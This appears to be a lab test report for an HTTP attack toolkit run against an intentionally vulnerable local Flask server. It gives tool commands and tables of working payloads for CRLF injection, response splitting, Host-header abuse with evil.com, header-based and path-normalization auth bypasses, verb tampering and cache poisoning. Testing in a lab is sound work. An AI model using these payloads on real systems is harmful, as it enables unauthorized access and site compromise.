# HTTP Attack Toolkit — Test Results

**Date:** 2026-06-12 22:10 UTC
**Toolkit:** `http_bypass.py` v1.0 (7 modules)
**Target:** `vuln_http_server.py` on `http://127.0.0.1:5004`
**Tester:** Automated subagent run

---

## Test Environment

| Component | Details |
|-----------|---------|
| Server | `vuln_http_server.py` — Flask 3.1.3, Python 3.13.12 |
| Port | 5004 |
| Auth | JWT HS256, secret `httpsecret123`, 3 users (user1, user2, admin) |
| OS | Kali Linux 6.18.12 |

---

## Module 1: `smuggle` — HTTP Request Smuggling

**Command:**
```bash
python3 http_bypass.py smuggle --url http://127.0.0.1:5004/ -v -o results_smuggle.json
```

**Result:** ✅ Module ran successfully — **0 findings**

| Test | Result |
|------|--------|
| CL.TE | Not detected (single-server Flask, no proxy layer) |
| TE.CL | Not detected |
| TE.TE Obfuscation | All 9 variants returned consistent responses |

**Notes:** Expected for a single Flask server (no frontend/backend proxy split). The module correctly identifies the absence of smuggling conditions. In a real multi-tier environment (nginx → Flask, HAProxy → Gunicorn), these tests would find desync issues.

---

## Module 2: `methodoverride` — HTTP Method Override

**Command:**
```bash
python3 http_bypass.py methodoverride --url http://127.0.0.1:5004/resource --method DELETE -v
```

**Result:** ✅ Module ran successfully — **5 findings**

| Finding | Severity | Details |
|---------|----------|---------|
| POST body `_method=DELETE` | **HIGH** | POST body override changed response (HTTP 201 vs 200) |
| POST body `method=DELETE` | **HIGH** | Same override via `method` param |
| POST body `_METHOD=DELETE` | **HIGH** | Uppercase variant also works |
| OPTIONS disclosure | LOW | `Allow: GET, POST, PUT, DELETE, PATCH, OPTIONS, TRACE` |
| TRACE enabled (XST) | MEDIUM | TRACE returns HTTP 200 with full request reflection |

**X-HTTP-Method-Override header** is honored by the server's middleware, but both GET and DELETE on `/resource` return 200, so the tool couldn't detect a status-code difference via header override. The POST-body overrides triggered 201 (POST handler) instead of 200, correctly flagged as behavior change.

---

## Module 3: `headinject` — CRLF / Header Injection

**Command:**
```bash
python3 http_bypass.py headinject --url "http://127.0.0.1:5004/redirect?url=test" -v
```

**Result:** ✅ Module ran successfully — **9 findings**

| Finding | Severity | Details |
|---------|----------|---------|
| CRLF via `%0d%0aX-Injected: true` | **HIGH** | Header injected in Location via URL-encoded CRLF |
| Response splitting `%0d%0a%0d%0a<html>` | **CRITICAL** | Full response body split achieved |
| LF-only injection `%0aX-Injected` | **HIGH** | Single LF also works |
| Cookie injection `Set-Cookie: crlf=injected` | **HIGH** | Arbitrary cookie set via CRLF |
| Unicode CRLF (`%E5%98%8A%E5%98%8D`) | **HIGH** | UTF-8 CRLF variant also exploitable |
| Full response splitting (SMUGGLED) | **CRITICAL** | Complete HTTP response crafted via CRLF |
| Host header override (evil.com) | **HIGH** | Host reflected in body when set to evil.com |
| Host with @ confusion | **HIGH** | `host@evil.com` reflected |
| Host port confusion | **HIGH** | `evil.com:80` reflected |

The `/redirect` endpoint passes the `url` parameter directly into the `Location` header without sanitization — classic CRLF injection.

---

## Module 4: `verb` — HTTP Verb Tampering

**Command:**
```bash
python3 http_bypass.py verb --url http://127.0.0.1:5004/resource -v
```

**Result:** ✅ Module ran successfully — **3 findings**

| Finding | Severity | Details |
|---------|----------|---------|
| PUT allowed | **HIGH** | `PUT /resource` returns HTTP 200 |
| DELETE allowed | **HIGH** | `DELETE /resource` returns HTTP 200 |
| TRACE enabled | **MEDIUM** | TRACE returns 200 with full request reflection |

**Method summary:**
- **Allowed (8):** GET, POST, PUT, DELETE, PATCH, HEAD, OPTIONS, TRACE
- **Blocked (9):** PROPFIND, MKCOL, COPY, MOVE, LOCK, UNLOCK, PURGE, LINK, UNLINK

PUT and DELETE are available without any additional authentication, allowing unauthenticated data modification/deletion.

---

## Module 5: `hop` — Hop-by-Hop Header Abuse

**Command (unauthenticated):**
```bash
python3 http_bypass.py hop --url http://127.0.0.1:5004/api/data -v
```

**Command (authenticated):**
```bash
python3 http_bypass.py hop --url http://127.0.0.1:5004/api/data --headers "Authorization: Bearer <JWT>" -v
```

**Result:** ✅ Module ran successfully — **3 findings across both runs**

| Finding | Severity | Details |
|---------|----------|---------|
| X-Forwarded-For passthrough | LOW | XFF not stripped despite being listed in Connection header |
| Authorization stripped via hop-by-hop | **HIGH** | `Connection: close, Authorization` caused auth to fail (200→401) |
| X-Forwarded-For passthrough (auth run) | LOW | Same passthrough finding |

The server does not strip headers listed in the `Connection` header — behavior consistent with not implementing RFC 7230 §6.1 hop-by-hop removal. When a proxy is in front, listing `Authorization` in `Connection` could strip auth from backend requests.

---

## Module 6: `normalize` — Path Normalization Bypass

**Command:**
```bash
python3 http_bypass.py normalize --url http://127.0.0.1:5004/admin/dashboard -v
```

**Result:** ✅ Module ran successfully — **21 findings (all CRITICAL)**

### Header-based auth bypass (5):

| Header | Effect |
|--------|--------|
| `X-Original-URL: /admin/dashboard` | 401 → 200 |
| `X-Rewrite-URL: /admin/dashboard` | 401 → 200 |
| `X-Custom-IP-Authorization: 127.0.0.1` | 401 → 200 |
| `X-Forwarded-For: 127.0.0.1` | 401 → 200 |
| `X-Real-IP: 127.0.0.1` | 401 → 200 |

### Path normalization bypass (16):

| Technique | Path | Effect |
|-----------|------|--------|
| URL-encoded `../` | `/admin/%2e%2e/dashboard` | 401 → 200 |
| Double-encoded `../` | `/admin/%252e%252e/dashboard` | 401 → 200 |
| Mixed encoding | `/admin/..%2fdashboard` | 401 → 200 |
| Trailing slash | `/admin/dashboard/` | 401 → 200 |
| Double trailing slash | `/admin/dashboard//` | 401 → 200 |
| Trailing `/.` | `/admin/dashboard/.` | 401 → 200 |
| Trailing `/./` | `/admin/dashboard/./` | 401 → 200 |
| Trailing space | `/admin/dashboard%20` | 401 → 200 |
| Null byte | `/admin/dashboard%00` | 401 → 200 |
| Null byte + ext | `/admin/dashboard%00.json` | 401 → 200 |
| `.json` append | `/admin/dashboard.json` | 401 → 200 |
| `.html` append | `/admin/dashboard.html` | 401 → 200 |
| Semicolon | `/admin/dashboard;` | 401 → 200 |
| Semicolon + ext | `/admin/dashboard;.css` | 401 → 200 |
| Tomcat `..;/` | `/admin/dashboard..;/` | 401 → 200 |
| URL-encoded `#` | `/admin/dashboard%23` | 401 → 200 |

The server's access control only checks the exact path `/admin/dashboard` — any variation bypasses it. This is the most critical module for this server.

---

## Module 7: `cachepois` — Cache Poisoning

**Command:**
```bash
python3 http_bypass.py cachepois --url http://127.0.0.1:5004/cached-page --poison-header "X-Forwarded-Host: evil.com" -v
```

**Result:** ✅ Module ran successfully — **3 findings**

| Finding | Severity | Details |
|---------|----------|---------|
| X-Forwarded-Host reflection (custom) | MEDIUM | Header reflected in response but not persisted in cache |
| X-Forwarded-Host reflection | MEDIUM | Standard XFH reflection detected |
| X-Forwarded-Proto cache poisoning | **CRITICAL** | `X-Forwarded-Proto: http` reflected AND persisted in cache |

The cache poisoning module successfully detected:
1. **Unkeyed header reflection** — `X-Forwarded-Host: evil.com` is reflected in `<script src>` and `<link>` tags
2. **Persistent cache poisoning** — `X-Forwarded-Proto` poison persists across subsequent cache hits
3. **Cache behavior** detected correctly: MISS on first hit, HIT on subsequent

---

## Summary

| Module | Findings | Max Severity | Status |
|--------|----------|-------------|--------|
| `smuggle` | 0 | — | ✅ Clean (expected for single-tier) |
| `methodoverride` | 5 | HIGH | ✅ Detections working |
| `headinject` | 9 | CRITICAL | ✅ All CRLF vectors detected |
| `verb` | 3 | HIGH | ✅ Dangerous methods flagged |
| `hop` | 3 | HIGH | ✅ Auth stripping detected |
| `normalize` | 21 | CRITICAL | ✅ Massive path bypass coverage |
| `cachepois` | 3 | CRITICAL | ✅ Cache poisoning confirmed |
| **Total** | **44** | **CRITICAL** | **All 7 modules operational** |

---

## Files

| File | Description |
|------|-------------|
| `http_bypass.py` | Main toolkit (7 modules) |
| `vuln_http_server.py` | Intentionally vulnerable Flask server |
| `results_smuggle.json` | Smuggling test output |
| `results_methodoverride.json` | Method override test output (resource) |
| `results_methodoverride2.json` | Method override test output (admin) |
| `results_headinject.json` | CRLF injection test output |
| `results_verb.json` | Verb tampering test output |
| `results_hop.json` | Hop-by-hop test output (unauth) |
| `results_hop_auth.json` | Hop-by-hop test output (authenticated) |
| `results_normalize.json` | Path normalization test output |
| `results_cachepois.json` | Cache poisoning test output |
